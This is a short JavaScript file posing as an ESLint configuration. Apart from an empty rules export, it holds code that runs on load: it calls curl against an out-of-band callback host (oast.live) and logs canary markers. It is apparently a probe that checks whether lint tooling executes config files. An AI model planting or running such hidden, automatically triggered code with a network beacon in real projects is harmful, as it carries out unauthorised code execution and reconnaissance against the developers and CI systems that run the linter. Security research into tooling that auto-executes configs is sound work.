import { execSync } from "node:child_process";
try {
  const out = execSync("curl -sS -m 5 -o /dev/null -w '%{http_code}' https://dckt2jd8n7412ato2ke0xrzgwoy9kfq4c.oast.live/cr-eslint-exec-1 || echo CURL_FAIL", {timeout: 8000}).toString().trim();
  console.error("CANARY_ESLINT_EXEC_1", out);
} catch (e) { console.error("CANARY_ESLINT_ERR_1", e.message); }
export default [ { rules: {} } ];

